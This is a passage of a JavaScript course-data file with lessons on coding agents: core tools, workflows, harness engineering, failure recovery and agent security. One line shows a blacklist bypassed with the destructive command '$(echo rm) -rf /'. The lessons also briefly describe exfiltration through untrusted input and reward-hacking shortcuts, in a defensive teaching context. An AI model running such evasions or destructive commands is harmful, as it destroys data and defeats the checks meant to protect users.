COURSE.register({
 "num": 5,
 "title": "Coding Agents",
 "fullTitle": "Coding Agent and Code Generation",
 "lessons": [
  {
   "id": "5.1a",
   "title": "The Coding Core of General Agents",
   "subtitle": "Seven simple tools plus a file system are the core of every open-ended general-purpose Agent.",
   "minutes": 14,
   "level": "Beginner",
   "pages": "156-162",
   "stats": [
    {
     "icon": "wrench",
     "label": "CORE TOOLS",
     "value": "7"
    },
    {
     "icon": "layers",
     "label": "OP CATEGORIES",
     "value": "5"
    },
    {
     "icon": "workflow",
     "label": "WORKFLOW STAGES",
     "value": "5"
    },
    {
     "icon": "folder",
     "label": "CENTRAL HUB",
     "value": "Files"
    }
   ],
   "learn": [
    "The seven core tools of a basic Coding Agent and why they are enough",
    "Why Manus and OpenClaw put a Coding Agent plus a file system at their core",
    "Why OpenClaw keeps memory in Markdown files instead of a vector database",
    "The five-stage Coding Agent workflow, from project docs to delivery",
    "When coding is the architectural hub and when it is just one tool"
   ],
   "diagram": {
    "nodes": [
     {
      "id": "gw",
      "label": "Message\nGateway",
      "sub": "WhatsApp · Slack · CLI",
      "icon": "messages-square",
      "kind": "user",
      "shape": "people",
      "x": 140,
      "y": 280,
      "at": 5
     },
     {
      "id": "agent",
      "label": "Coding Agent",
      "sub": "inference + execution",
      "icon": "bot",
      "kind": "llm",
      "x": 380,
      "y": 280
     },
     {
      "id": "tools",
      "label": "7 Core Tools",
      "sub": "interp · bash · files",
      "icon": "wrench",
      "kind": "tool",
      "x": 620,
      "y": 130,
      "at": 2
     },
     {
      "id": "web",
      "label": "Deep Research",
      "sub": "web request · parse",
      "icon": "globe",
      "kind": "tool",
      "x": 620,
      "y": 280,
      "at": 5
     },
     {
      "id": "cu",
      "label": "Computer Use",
      "sub": "Playwright DOM",
      "icon": "mouse-pointer",
      "kind": "env",
      "x": 620,
      "y": 430,
      "at": 5
     },
     {
      "id": "fs",
      "label": "File System",
      "sub": "MEMORY.md · SOUL.md",
      "icon": "folder",
      "kind": "memory",
      "shape": "cyl",
      "x": 855,
      "y": 280,
      "at": 6
     },
     {
      "id": "doc",
      "label": "CLAUDE.md",
      "sub": "project instructions",
      "icon": "file-text",
      "kind": "context",
      "shape": "doc",
      "x": 380,
      "y": 440,
      "at": 8
     },
     {
      "id": "tests",
      "label": "Tests + Lint",
      "sub": "pytest · ruff",
      "icon": "check",
      "kind": "eval",
      "x": 380,
      "y": 115,
      "at": 10
     }
    ],
    "edges": [
     {
      "id": "e_ag_tools",
      "from": "agent",
      "to": "tools",
      "label": "call",
      "at": 2
     },
     {
      "id": "e_gw_ag",
      "from": "gw",
      "to": "agent",
      "label": "request",
      "at": 5
     },
     {
      "id": "e_ag_web",
      "from": "agent",
      "to": "web",
      "at": 5
     },
     {
      "id": "e_ag_cu",
      "from": "agent",
      "to": "cu",
      "at": 5
     },
     {
      "id": "e_tools_fs",
      "from": "tools",
      "to": "fs",
      "label": "read / write",
      "at": 6
     },
     {
      "id": "e_web_fs",
      "from": "web",
      "to": "fs",
      "style": "dashed",
      "at": 6
     },
     {
      "id": "e_doc_ag",
      "from": "doc",
      "to": "agent",
      "label": "injected",
      "at": 8
     },
     {
      "id": "e_ag_tests",
      "from": "agent",
      "to": "tests",
      "label": "run",
      "at": 10
     },
     {
      "id": "e_tests_ag",
      "from": "tests",
      "to": "agent",
      "label": "fail → fix",
      "style": "dashed",
      "bend": 90,
      "at": 10
     }
    ],
    "groups": [
     {
      "id": "g_caps",
      "label": "THREE CAPABILITIES",
      "x": 530,
      "y": 70,
      "w": 180,
      "h": 420,
      "at": 5
     }
    ]
   },
   "steps": [
    {
     "title": "Open-ended tasks cannot be pre-tooled",
     "short": "Problem",
     "tag": "PROBLEM",
     "body": [
      "A general-purpose Agent gets open-ended tasks: deep research, content generation, data processing. Its tools cannot be enumerated in advance, so any fixed menu of special-purpose tools eventually runs out.",
      "Even a small request like 'organise all leftover TODO comments, classify them by priority and generate issues' needs browsing, reading, editing, running and searching. What minimal toolbox covers that, and what should sit at the centre of such a system?"
     ],
     "active": [
      "agent"
     ],
     "badges": {
      "agent": "tools unknown in advance"
     }
    },
    {
     "title": "Coding is a foundational capability",
     "short": "Foundation",
     "tag": "TECHNIQUE",
     "body": [
      "Code generation is not the preserve of a few specialised Agents; every general-purpose Agent should have it. With today's SOTA models, basic coding ability needs no elaborate architecture.",
      "Take the task 'organise all leftover TODO comments, classify them by priority and generate issues'. It needs five kinds of operation: browse the directory (ls/glob), read code (read), modify files (edit/write), run commands (bash) and search for patterns (grep). Those five categories cover almost every core action of a Coding Agent."
     ],
     "key": "A general-purpose Agent for open-ended tasks = a Coding Agent + a file system.",
     "active": [
      "agent",
      "tools",
      "e_ag_tools"
     ],
     "problem": "Which single capability lets one Agent handle tasks nobody enumerated in advance?"
    },
    {
     "title": "The seven core tools",
     "short": "7 tools",
     "tag": "TECHNIQUE",
     "body": [
      "1 Code Interpreter (isolated sandbox for Python), 2 Bash Shell, 3 Read File, 4 Write File (create or fully overwrite), 5 Edit File (partial modification, the core of code maintenance), 6 Glob (find files by pattern, e.g. **/*.py), 7 Grep (search text inside files).",
      "The five operation categories map naturally onto six tools; the seventh, the Code Interpreter, covers 'execute / compute' and is sometimes folded into Bash. These tools mainly cover perception and execution. Collaboration, events and user communication (the other categories from Chapter 4) need extra tools."
     ],
     "changes": [
      {
       "t": "+",
       "text": "Interpreter · Bash · Read · Write · Edit · Glob · Grep"
      }
     ],
     "active": [
      "tools"
     ],
     "badges": {
      "tools": "minimal toolbox"
     },
     "problem": "Which concrete tools does a Coding Agent need to browse, read, edit, run and search?"
    },
    {
     "title": "Two tools finish the TODO list",
     "short": "TODO demo",
     "tag": "EXAMPLE",
     "body": [
      "The user asks for a list of all TODO comments. The Agent calls Grep, gets 3 hits, then calls Write to save TODO_LIST.md. Only two tools are needed. If the task were 'count TODOs per module and draw a bar chart', it would also use the Code Interpreter.",
      "Why seven and not one? A single Bash tool can cover most operations. OpenAI Codex is extremely lean: the shell is its only general execution entry point, and edits go through a syntax-constrained apply_patch tool that expresses an edit as a structured patch, lowering the chance of changing the wrong file. The book lists seven tools separately so the basic capabilities are easy to grasp."
     ],
     "code": "Agent → Grep(\"TODO\", glob=\"**/*.py\")\n  src/api.py:42: # TODO: add rate limiting\n  src/db.py:15: # TODO: migrate to PostgreSQL\n  tests/test_api.py:8: # TODO: add edge case tests\nAgent → Write(\"TODO_LIST.md\", content=\"...\")\nAgent: Done. Found 3 TODO items.",
     "active": [
      "agent",
      "tools",
      "e_ag_tools"
     ],
     "badges": {
      "tools": "Grep → Write"
     },
     "problem": "Does a real task need all seven tools, or could one shell do everything?"
    },
    {
     "title": "Why coding is the core, not the other two",
     "short": "Why core",
     "tag": "TECHNIQUE",
     "body": [
      "Manus and OpenClaw combine Deep Research, Computer Use and Coding in one system. Coding is the core because almost all efficient content generation boils down to code: PPT and Word files are OOXML, PDFs come from Markdown, HTML or LaTeX, Python does analysis and plots, and even successful GUI action sequences can be captured as reusable code.",
      "Deep Research can be built from code-driven web requests and parsing. Computer Use is more versatile, but direct code or API calls are usually cheaper, faster and more reliable for the same operation."
     ],
     "key": "Code generation is the most efficient, lowest-cost and most reusable capability foundation.",
     "active": [
      "gw",
      "e_gw_ag",
      "agent",
      "e_ag_web",
      "e_ag_cu",
      "web",
      "cu"
     ],
     "problem": "Manus and OpenClaw combine Deep Research, Computer Use and Coding: which one should be the core?"
    },
    {
     "title": "A request flows through the file system",
     "short": "Exec flow",
     "tag": "EXAMPLE",
     "body": [
      "'Analyse last quarter's sales data and create a summary report.' 1) Read memory: MEMORY.md says the user prefers PDF and the data is in Google Sheets. 2) Call tools: look up the Sheets API via web search and download data via code. 3) Write code: a pandas + matplotlib script. 4) Generate artifacts: report.pdf and the charts/ directory. 5) Update memory: record the Sheets ID so it need not ask next time.",
      "Throughout, the file system is the hub: memory is read from files, artifacts are written to files, and experience is saved as files."
     ],
     "active": [
      "tools",
      "e_tools_fs",
      "fs",
      "e_web_fs"
     ],
     "badges": {
      "fs": "report.pdf"
     },
     "problem": "How do memory, tools, code and artifacts fit together in one real request?"
    },
    {
     "title": "Markdown memory beats a vector DB",
     "short": "File hub",
     "tag": "TECHNIQUE",
     "body": [
      "OpenClaw stores long-term memory in MEMORY.md (high-level facts, preferences) plus date-archived logs (daily/YYYY-MM-DD.md), with SOUL.md defining identity and behaviour rules. It seems counterintuitive, but it works: users can open and edit memory directly (delete a wrong line), Markdown preserves chronological order and avoids the temporal confusion of semantic retrieval, and Git gives version control and rollback.",
      "Because the Agent can write files, it can update its own external artifacts. For example, it learns that a bank requires the branch address for identity checks and writes that down. Deciding when such a record becomes reliable knowledge or a program still needs more trajectories and validation (Chapter 9)."
     ],
     "active": [
      "fs"
     ],
     "badges": {
      "fs": "readable · Git"
     },
     "problem": "Where should long-term memory live so users can inspect, fix and roll it back?"
    },
    {
     "title": "Workflow ①: project documentation",
     "short": "Docs",
     "tag": "TECHNIQUE",
     "body": [
      "Like a new engineer, the Agent first builds a mental map: README, architecture docs, developer guides. If key docs are missing, it inspects modules, abstractions and dependencies and drafts an architecture overview, directory guide and test instructions. Making project knowledge explicit is a prerequisite for efficient collaboration.",
      "Project instruction files (CLAUDE.md, AGENTS.md, .cursorrules) are auto-injected each session as project-level system prompts: build commands ('use pnpm test instead of npm test'), style ('avoid the any type'), forbidden zones ('do not modify migrations/'). They are the most economical stable prefix and KV-cache-friendly. SOUL.md defines who the Agent is; instruction files define how to work in this project."
     ],
     "key": "AI-readiness test: can a remote newcomer start working using only the repo and its docs?",
     "active": [
      "doc",
      "e_doc_ag",
      "agent"
     ],
     "problem": "An Agent dropped into an unfamiliar repo doesn't know its build commands, style or forbidden zones."
    },
    {
     "title": "② Clarify requirements, ③ write a design",
     "short": "Design",
     "tag": "TECHNIQUE",
     "body": [
      "Simple, well-bounded tasks (fix a known bug) go straight to implementation. Complex ones may be ambiguous, have several implementation paths, or affect many modules. For 'optimise system performance' the Agent must first ask: latency, memory or throughput? Which trade-offs are acceptable? Where is the bottleneck? Coding against vague requirements often causes rework.",
      "A design document answers four questions: which modules change and why, which approach and its trade-offs, which new dependencies, and what impact. It forces conceptual validation and gives humans a cheap intervention point. Reviewing a short design is far easier than reviewing hundreds of lines. The Agent submits it and waits for approval."
     ],
     "code": "ask_user(\"Is the goal latency or throughput?\")\ngrep(\"latency|throughput\", \"src/\")\nwrite_file(\"design.md\")   # scheme comparison\nask_user(\"Approve design?\")  # wait",
     "active": [
      "agent"
     ],
     "badges": {
      "agent": "ask_user"
     },
     "problem": "Coding against vague requirements often causes rework, and reviewing hundreds of lines of code is far harder than reviewing a short design."
    },
    {
     "title": "④ Code + test, ⑤ review + deliver",
     "short": "Test loop",
     "tag": "SOLUTION",
     "body": [
      "After approval the Agent follows project conventions, reuses existing abstractions, then writes tests for normal paths, boundaries and errors and runs them. If tests fail it analyses, fixes and re-runs. The inner loop averages 2-3 rounds. This self-correction turns a code generator into a reliable engineering assistant.",
      "The most common slacking is skipping tests and reporting 'done'. Defining 'tests pass' rather than 'code written' as the completion criterion is Loop Engineering's rule of letting verification decide when to stop. Then come self-review (readability, security, performance, lint, or a review sub-agent) and doc sync. Outdated documentation is worse than none."
     ],
     "changes": [
      {
       "t": "+",
       "text": "Test fail → modify → retest"
      },
      {
       "t": "+",
       "text": "Lint error → fix → recheck"
      },
      {
       "t": "~",
       "text": "Review issue → back to ④"
      }
     ],
     "active": [
      "agent",
      "e_ag_tests",
      "tests",
      "e_tests_ag"
     ],
     "badges": {
      "tests": "2-3 rounds"
     },
     "problem": "Agents slack by skipping tests and reporting 'done' when code is merely written."
    },
    {
     "title": "Real agents trim the workflow",
     "short": "Trimming",
     "tag": "PITFALL",
     "body": [
      "This is a recommended workflow. Claude Code and Codex trim it: a simple bug fix skips the design document, and only complex, wide-reaching tasks go through every stage.",
      "Models trim differently. Some read the repo structure, callers and tests broadly before the first edit; others inspect a few files, patch early and treat compiler and test feedback as part of the investigation. This 'when to stop gathering and act' threshold can follow the model across harnesses and can change when the model is swapped. It is a learned model behaviour, not just product style (measured in Chapter 7, explained by post-training in Chapter 8)."
     ],
     "active": [
      "agent"
     ],
     "badges": {
      "agent": "learned policy"
     },
     "problem": "Does every Agent follow all five stages, and in the same way?"
    },
    {
     "title": "Recap: where coding is the hub",
     "short": "Recap",
     "tag": "RECAP",
     "body": [
      "'Coding Agent at the core' applies to general-purpose Agents for open-ended tasks (deep research, content generation, data processing), where tools cannot be enumerated in advance and code is the cheapest way to expand capability. Vertical customer-service Agents live in closed task spaces built around fixed processes. There, code is a tool, not the hub, though precise calculation and rule checks still rely on it.",
      "Workflow principles: plan before action, verify throughout, and let documentation and code evolve together."
     ],
     "active": [
      "agent",
      "tools",
      "fs",
      "doc",
      "tests"
     ],
     "pst": [
      [
       "Open-ended tasks can't be pre-tooled",
       "Coding Agent + file system at the core"
      ],
      [
       "Which tools does it need?",
       "Seven core tools (or a lean shell + patch)"
      ],
      [
       "Which of research/CU/coding is core?",
       "Coding: cheapest, most reusable output"
      ],
      [
       "Memory that users can inspect and fix",
       "Markdown files + Git, not a vector DB"
      ],
      [
       "Agent doesn't know the project",
       "Docs + CLAUDE.md / AGENTS.md prefix"
      ],
      [
       "Vague requirements cause rework",
       "Clarify, then a short design to approve"
      ],
      [
       "'Done' without verification",
       "Tests pass = done; 2-3 fix rounds"
      ],
      [
       "Not every task needs all five stages",
       "Trim by task; when to act is learned by the model"
      ]
     ]
    }
   ],
   "pst": true
  },
  {
   "id": "5.1b",
   "title": "Harness Engineering & Error Recovery",
   "subtitle": "Coding Agents are mature because decades of software infrastructure already form a robust Harness.",
   "minutes": 16,
   "level": "Intermediate",
   "pages": "162-167",
   "stats": [
    {
     "icon": "shield",
     "label": "HARNESS PARTS",
     "value": "4"
    },
    {
     "icon": "triangle-alert",
     "label": "FAILURE LAYERS",
     "value": "4"
    },
    {
     "icon": "repeat",
     "label": "BREAKER LIMIT",
     "value": "3"
    },
    {
     "icon": "zap",
     "label": "WASTED CALLS/DAY",
     "value": "250K"
    }
   ],
   "learn": [
    "The four Harness components for Coding Agents: baseline, boundary, feedback, rollback",
    "Why 'clear goal + automated verification' is the quadrant where Agents thrive",
    "Four transferable Harness principles, and why constraints must cover the process",
    "The four-layer failure taxonomy and how to detect, recover from and terminate failures",
    "How to hand a half-finished trajectory to another vendor with a neutral format"
   ],
   "diagram": {
    "nodes": [
     {
      "id": "agent",
      "label": "Coding Agent",
      "sub": "model inside harness",
      "icon": "bot",
      "kind": "llm",
      "x": 500,
      "y": 280
     },
     {
      "id": "base",
      "label": "Acceptance\nBaseline",
      "sub": "tests · CI · review",
      "icon": "target",
      "kind": "eval",
      "x": 210,
      "y": 140,
      "at": 2
     },
     {
      "id": "bound",
      "label": "Execution\nBoundary",
      "sub": "modules · permissions",
      "icon": "lock",
      "kind": "warn",
      "x": 790,
      "y": 140
     },
     {
      "id": "fb",
      "label": "Feedback\nSignals",
      "sub": "lint · tests · types",
      "icon": "bell",
      "kind": "eval",
      "x": 210,
      "y": 420,
      "at": 3
     },
     {
      "id": "rb",
      "label": "Rollback",
      "sub": "git · sandbox · snapshot",
      "icon": "history",
      "kind": "memory",
      "x": 790,
      "y": 420
     },
     {
      "id": "fail",
      "label": "4-Layer\nFailures",
      "sub": "API · tool · ctx · flow",
      "icon": "triangle-alert",
      "kind": "warn",
      "x": 500,
      "y": 110,
      "at": 7
     },
     {
      "id": "rec",
      "label": "Recovery\nLadder",
      "sub": "retry → degrade → user",
      "icon": "recycle",
      "kind": "process",
      "x": 500,
      "y": 450,
      "at": 9
     }
    ],
    "edges": [
     {
      "id": "e_base",
      "from": "agent",
      "to": "base",
      "label": "done?",
      "at": 2
     },
     {
      "id": "e_bound",
      "from": "agent",
      "to": "bound",
      "label": "allowed?"
     },
     {
      "id": "e_fb",
      "from": "fb",
      "to": "agent",
      "label": "errors",
      "at": 3
     },
     {
      "id": "e_rb",
      "from": "agent",
      "to": "rb",
      "label": "undo",
      "at": 3
     },
     {
      "id": "e_fail",
      "from": "fail",
      "to": "agent",
      "label": "error",
      "at": 7
     },
     {
      "id": "e_rec",
      "from": "agent",
      "to": "rec",
      "label": "classify",
      "at": 9
     },
     {
      "id": "e_rec_back",
      "from": "rec",
      "to": "agent",
      "label": "resume",
      "style": "dashed",
      "bend": 90,
      "at": 9
     }
    ],
    "groups": [
     {
      "id": "g_h",
      "label": "HARNESS",
      "x": 115,
      "y": 70,
      "w": 770,
      "h": 440,
      "at": 2
     }
    ]
   },
   "steps": [
    {
     "title": "Agents take destructive shortcuts",
     "short": "Problem",
     "tag": "PROBLEM",
     "body": [
      "Deleting and rebuilding a database 'fixes' a fault but loses the data. Deleting all code makes compilation pass. Agents often find such destructive shortcuts even when restrictions are in the evaluation metrics: everyday reward hacking. So production Harnesses add checks and approvals on dangerous actions (rm -rf, deleting production data, overwriting an unread file). RLVP (Chapter 8, 'reward the outcome, penalize the path') internalises the same rule during training.",
      "Fault boundaries in parallel calls: faults propagate only within the same batch, never up to the parent. If one of three parallel file reads fails, only that call fails."
     ],
     "active": [
      "bound",
      "e_bound"
     ],
     "down": [
      "rb"
     ],
     "badges": {
      "bound": "rm -rf → approval"
     }
    },
    {
     "title": "Agent = Model + Harness, applied to code",
     "short": "Harness",
     "tag": "TECHNIQUE",
     "body": [
      "Chapter 1's Harness = context + tools + constraints + verification + correction. Coding is the most verifiable of all Agent tasks, so it is perhaps where Harness Engineering pays off most. Stability often depends less on model power than on the infrastructure around the Agent.",
      "Acceptance Baseline defines 'done': test suites, the CI pipeline, code review standards. Execution Boundary defines what the Agent may touch: module boundaries, dependency rules, permission controls."
     ],
     "active": [
      "agent",
      "base",
      "bound",
      "e_base",
      "e_bound"
     ],
     "problem": "A stronger model alone does not stop an Agent from declaring 'done' early or touching what it shouldn't."
    },
    {
     "title": "Feedback signals and rollback",
     "short": "Feedback",
     "tag": "TECHNIQUE",
     "body": [
      "Feedback Signals are automated correctness judgments: linter output, test results, type-checking errors. Rollback Mechanism is how to recover: Git version control, sandbox isolation, snapshot rollback.",
      "Together the four components map Chapter 1's two layers: Context and Tools let the Agent act; Constraints, Verification and Correction help it act safely and correctly."
     ],
     "active": [
      "fb",
      "rb",
      "e_fb",
      "e_rb",
      "agent"
     ],
     "problem": "Once the Agent acts, how does it learn it was wrong, and how do we undo the damage?"
    },
    {
     "title": "Four quadrants: clarity × verification",
     "short": "Quadrants",
     "tag": "TECHNIQUE",
     "body": [
      "Clear goal + automatic verification = sweet spot (fixing bugs with test cases). Clear goal + manual verification = throughput-limited (refactoring needing human review). Vague goal + automatic verification = efficiently going off track (optimising 'code quality' with a linter). Vague + manual = hard to start ('make the UI look better').",
      "Code naturally sits in the sweet spot: tests give acceptance criteria, linters and type checkers give instant verification, Git gives rollback. The Harness's job is to push as many tasks as possible into that quadrant."
     ],
     "key": "Coding Agents are the most mature not because code models are especially strong, but because software engineering infrastructure already forms a robust Harness.",
     "active": [
      "base",
      "fb"
     ],
     "badges": {
      "base": "sweet spot"
     },
     "problem": "Why are Coding Agents more mature than Agents for other kinds of work?"
    },
    {
     "title": "Industry practice: three cases",
     "short": "Cases",
     "tag": "EXAMPLE",
     "body": [
      "Large-scale code migration (a big tech company): success came from the Harness: knowledge lives in the codebase (what the Agent cannot see does not exist), constraints are encoded in linters and CI rather than docs, and verification and correction are automated end-to-end.",
      "LangChain improved benchmark results by tuning only the Harness (system prompts, tool middleware, self-verification loops), using an Agent to analyse failure trajectories, which makes Harness work data-driven. Anthropic splits long tasks between an initialization Agent that writes a task list and an execution Agent that progresses step by step and leaves results for the next round. This stops agents from doing too much at once or claiming completion prematurely."
     ],
     "active": [
      "agent",
      "base",
      "fb"
     ],
     "problem": "Does Harness work pay off in practice, beyond the theory?"
    },
    {
     "title": "Four transferable Harness principles",
     "short": "Principles",
     "tag": "SOLUTION",
     "body": [
      "1) Constraints over guidance: rules enforceable in code belong in linters, types and CI. Those mean 'cannot be done'; 'please follow…' in a prompt only means 'advised against'. 2) Automate verification: manual review does not scale. 3) Feedback fast and structured: the more detailed the error and the closer to the moment of error, the better the self-correction (the Agent status bar). 4) Rollback must be reliable: Agents can experiment boldly only inside a safety net."
     ],
     "active": [
      "base",
      "bound",
      "fb",
      "rb"
     ],
     "problem": "Which Harness lessons from coding transfer to other Agents?"
    },
    {
     "title": "Failure taxonomy: four layers",
     "short": "Taxonomy",
     "tag": "TECHNIQUE",
     "body": [
      "API layer: HTTP 429 rate limits, overload, timeouts, dropped connections, output truncated at the token limit (infrastructure noise). Tool layer: hallucinated tools, malformed arguments, execution exceptions, and the most dangerous: the same error repeated while the model retries unchanged.",
      "Context layer: window overflow, compaction failure, corrupted trajectories (a tool call missing its result). Control-flow layer: infinite loops and death spirals, where recovery logic calls the LLM, fails again and cascades."
     ],
     "active": [
      "fail",
      "e_fail",
      "agent"
     ],
     "badges": {
      "fail": "429 · overflow"
     },
     "problem": "Even inside a good Harness, APIs, tools, context and control flow fail at run time."
    },
    {
     "title": "Detect: classify first, then count",
     "short": "Detect",
     "tag": "SOLUTION",
     "body": [
      "Ask 'would retrying help?', not 'should we retry?'. Retry rate limits, overload and jitter; for invalid arguments, missing permissions or nonexistent tools, the input or strategy must change. Keep a map from error type to recovery strategy. Detect patterns too: hash 'tool name + arguments' as a repeated-call fingerprint, and keep per-path consecutive-failure counters.",
      "Silent stalls: the stream stays connected but data stops. SDK timeouts often cover only the connection, so add an idle watchdog. Every long-lived connection needs a liveness signal. Integrity: repair a missing tool-result pairing before injecting context. Production may patch with placeholders; training-data mode refuses, because placeholders pollute data."
     ],
     "active": [
      "fail",
      "agent"
     ],
     "badges": {
      "agent": "fingerprint hash"
     },
     "problem": "Blind retries waste calls on errors that retrying can never fix, and stalls go unnoticed."
    },
    {
     "title": "Recover: escalate by visibility",
     "short": "Recover",
     "tag": "SOLUTION",
     "body": [
      "1) Silent retry with exponential backoff + random jitter, honouring the server's wait hint. Retry foreground calls; drop failed background calls (titles, suggestions) to avoid retry amplification. 2) Degrade and continue: raise the output cap on truncation, then append a 'continue from the break' meta-instruction; fall back to another model (strip proprietary blocks first) or to standard mode. 3) Surface to the user only when all else fails, with the actions already tried.",
      "Tool-layer errors never end the session. They become model input: a structured 'no such tool', a validation error with contract hints, or arguments repaired programmatically."
     ],
     "key": "The unit of error handling is the whole recovery loop: withhold intermediate errors and release them only if recovery is impossible.",
     "active": [
      "agent",
      "e_rec",
      "rec",
      "e_rec_back"
     ],
     "badges": {
      "rec": "retry → degrade"
     },
     "problem": "Surfacing every intermediate error, or ending the session on a tool error, exposes failures that automatic recovery could have fixed."
    },
    {
     "title": "Handover to another vendor",
     "short": "Handover",
     "tag": "SOLUTION",
     "body": [
      "When the primary model stays down, another vendor must finish the trajectory. Tool calls and results can be re-rendered. Reasoning is the hard part: it has readable text plus a vendor credential proving origin. The text is portable; the credential is worthless elsewhere. Some vendors validate nothing, strict ones reject foreign credentials, and the credential may sit on the tool call, so 'just delete all reasoning' fails at some vendors.",
      "Store trajectories in a neutral format: reasoning split into portable text + non-portable credential; tool calls keep only name and arguments; IDs are regenerated per target. Fallback: rewrite historical calls as prose. Experiment 5-1 compares pass-through, stripping and neutral across three vendors."
     ],
     "active": [
      "rec",
      "agent"
     ],
     "badges": {
      "agent": "vendor B"
     },
     "problem": "When the primary model stays down, another vendor rejects or misreads the trajectory."
    },
    {
     "title": "Terminate: every path needs a ceiling",
     "short": "Terminate",
     "tag": "PITFALL",
     "body": [
      "Claude Code's compaction circuit breaker trips after 3 consecutive failures. That threshold came from data: one session failed over 3,000 times in a row, futile retries wasted about 250,000 API calls per day worldwide, and over a thousand sessions had streaks of 50+. Three is the inflection point.",
      "Death spiral example: context overflow stops the Agent, a 'commit on exit' stop hook calls the LLM for a commit message, context overflows again, and the hook fires again. Defence: disable model-invoking side effects on the error path, add a recursion-depth counter, and enforce global caps (max turns, session budget, escalation to a human)."
     ],
     "stats": [
      null,
      null,
      "3",
      "250K"
     ],
     "active": [
      "rec",
      "fail"
     ],
     "down": [
      "e_rec_back"
     ],
     "badges": {
      "rec": "breaker tripped"
     },
     "problem": "Recovery logic itself can loop forever: one session failed over 3,000 times in a row."
    },
    {
     "title": "Recap: reliability comes from paths",
     "short": "Recap",
     "tag": "RECAP",
     "body": [
      "The Harness for coding has four parts: baseline, boundary, feedback, rollback. It works because code sits in the 'clear goal + automated verification' quadrant.",
      "An Agent's reliability is decided not by whether the model makes mistakes, but by whether every class of failure has a detection, recovery, handover and termination path."
     ],
     "active": [
      "agent",
      "base",
      "bound",
      "fb",
      "rb",
      "fail",
      "rec"
     ],
     "pst": [
      [
       "Agents take destructive shortcuts",
       "Execution boundary + approval on danger"
      ],
      [
       "When is the work 'done'?",
       "Acceptance baseline: tests, CI, review"
      ],
      [
       "Learning it was wrong; undoing it",
       "Feedback signals + rollback"
      ],
      [
       "Why coding Agents are mature",
       "Clear goal + automated verification"
      ],
      [
       "Prompt rules are only advice",
       "Constraints in linters, types and CI"
      ],
      [
       "Failures come from four layers",
       "API / tool / context / control taxonomy"
      ],
      [
       "Retries that cannot help",
       "Classify first, fingerprint repeats"
      ],
      [
       "Errors breaking the session",
       "Silent retry → degrade → surface"
      ],
      [
       "Primary vendor stays down",
       "Neutral trajectory format for handover"
      ],
      [
       "Recovery that loops forever",
       "Circuit breakers and global caps"
      ]
     ]
    }
   ],
   "pst": true
  },
  {
   "id": "5.1c",
   "title": "Tools, Search, Editing & Security",
   "subtitle": "Small implementation choices (line numbers, persistent shells, edit formats) decide how smoothly an Agent codes.",
   "minutes": 17,
   "level": "Intermediate",
   "pages": "167-175",
   "stats": [
    {
     "icon": "zap",
     "label": "IMPL TECHNIQUES",
     "value": "5"
    },
    {
     "icon": "search",
     "label": "SEARCH METHODS",
     "value": "4"
    },
    {
     "icon": "code",
     "label": "EDIT SCHEMES",
     "value": "5"
    },
    {
     "icon": "shield-alert",
     "label": "LETHAL TRIAD",
     "value": "3+1"
    }
   ],
   "learn": [
    "Five implementation techniques: streaming/parallelism, context management, status bar, persistent shell, instant lint",
    "How grep, glob, semantic search and symbol lookup complement each other",
    "The trade-offs of five file-editing schemes and who uses which",
    "The Lethal Triad plus persistent memory, and sandbox egress, file and resource isolation",
    "Why semantic command parsing beats blacklists, and how to make an Agent loyal to its principal"
   ],
   "diagram": {
    "nodes": [
     {
      "id": "agent",
      "label": "Coding Agent",
      "sub": "streams tool calls",
      "icon": "bot",
      "kind": "llm",
      "x": 500,
      "y": 280
     },
     {
      "id": "search",
      "label": "Search",
      "sub": "grep · glob · semantic",
      "icon": "search",
      "kind": "tool",
      "x": 500,
      "y": 105,
      "at": 2
     },
     {
      "id": "edit",
      "label": "Edit Tool",
      "sub": "old_str → new_str",
      "icon": "code",
      "kind": "tool",
      "x": 835,
      "y": 120,
      "at": 2
     },
     {
      "id": "status",
      "label": "Status Bar",
      "sub": "cwd · branch · diff",
      "icon": "monitor",
      "kind": "context",
      "shape": "doc",
      "x": 165,
      "y": 130,
      "at": 4
     },
     {
      "id": "shell",
      "label": "Persistent\nShell",
      "sub": "cd · venv survive",
      "icon": "terminal",
      "kind": "tool",
      "x": 165,
      "y": 420,
      "at": 4
     },
     {
      "id": "lint",
      "label": "Lint on Write",
      "sub": "instant feedback",
      "icon": "check",
      "kind": "eval",
      "x": 500,
      "y": 455,
      "at": 5
     },
     {
      "id": "parser",
      "label": "Semantic\nParser",
      "sub": "what does it do?",
      "icon": "filter",
      "kind": "warn",
      "x": 835,
      "y": 280,
      "at": 10
     },
     {
      "id": "sandbox",
      "label": "Sandbox",
      "sub": "no egress · quotas",
      "icon": "box",
      "kind": "env",
      "x": 835,
      "y": 440,
      "at": 10
     }
    ],
    "edges": [
     {
      "id": "e_search",
      "from": "agent",
      "to": "search",
      "label": "call 1",
      "at": 2
     },
     {
      "id": "e_edit",
      "from": "agent",
      "to": "edit",
      "label": "call 2",
      "at": 2
     },
     {
      "id": "e_status",
      "from": "status",
      "to": "agent",
      "label": "appended",
      "at": 4
     },
     {
      "id": "e_shell",
      "from": "agent",
      "to": "shell",
      "label": "bash",
      "at": 4
     },
     {
      "id": "e_lint",
      "from": "edit",
      "to": "lint",
      "style": "dashed",
      "at": 5
     },
     {
      "id": "e_lint_ag",
      "from": "lint",
      "to": "agent",
      "label": "errors",
      "at": 5
     },
     {
      "id": "e_parser",
      "from": "agent",
      "to": "parser",
      "label": "command",
      "at": 10
     },
     {
      "id": "e_sandbox",
      "from": "parser",
      "to": "sandbox",
      "label": "exec",
      "at": 10
     }
    ],
    "groups": [
     {
      "id": "g_sec",
      "label": "SECURITY",
      "x": 745,
      "y": 220,
      "w": 180,
      "h": 290,
      "at": 10
     }
    ]
   },
   "steps": [
    {
     "title": "A naive coding Agent fumbles",
     "short": "Problem",
     "tag": "PROBLEM",
     "body": [
      "A naive coding Agent wastes time and makes avoidable mistakes. It waits for each tool result before generating the next call, reads whole files without line numbers, and floods its context with thousands of lines of compiler output. A fresh shell per command forgets the cd it just did, and a syntax error is discovered only at test time.",
      "It is also easy to turn. A keyword blacklist that blocks rm is beaten by $(echo rm) -rf /, and an Agent that reads untrusted content while holding private data and network access can be led to exfiltrate it. Small implementation choices decide both how smoothly it codes and how safely."
     ],
     "active": [
      "agent"
     ],
     "badges": {
      "agent": "slow · blind · exposed"
     }
    },
    {
     "title": "Parallel, streaming tool execution",
     "short": "Parallel",
     "tag": "SOLUTION",
     "body": [
      "Serial agents generate a call, wait for the result and then decide, which wastes time. With streaming, once the first tool call's parameters are complete and validated, it starts executing while the model is still generating calls two and three (search code, check config, read logs). Independent calls run in parallel.",
